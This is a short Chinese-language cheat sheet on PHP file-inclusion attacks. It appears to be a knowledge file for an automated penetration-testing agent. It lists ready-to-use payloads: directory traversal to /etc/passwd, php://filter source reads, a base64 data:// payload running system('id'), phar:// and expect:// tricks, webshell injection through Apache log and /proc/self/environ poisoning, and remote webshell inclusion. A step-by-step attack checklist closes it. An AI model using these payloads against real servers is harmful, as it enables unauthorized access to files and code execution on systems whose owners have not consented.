---
tags: web,lfi,rfi,file inclusion,php
tools: exploit_templates, network_tool
---

# LFI/RFI 文件包含

LFI 检测: ../../../../etc/passwd, php://filter/convert.base64-encode/resource=index. PHP Wrapper 技巧: php://filter 读取源码, data:// 执行代码 (data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==), phar:// 反序列化, expect:// 命令执行 (需安装 expect 扩展). LFI 包含日志: /var/log/apache2/access.log 注入 PHP webshell. /proc/self/environ 包含 User-Agent 注入. RFI: 允许远程包含时可直接包含 webshell.

## Checklist

1. 检测参数; 2. 目录遍历测试; 3. PHP filter 读源码; 4. 找日志包含; 5. 尝试 data:// / phar://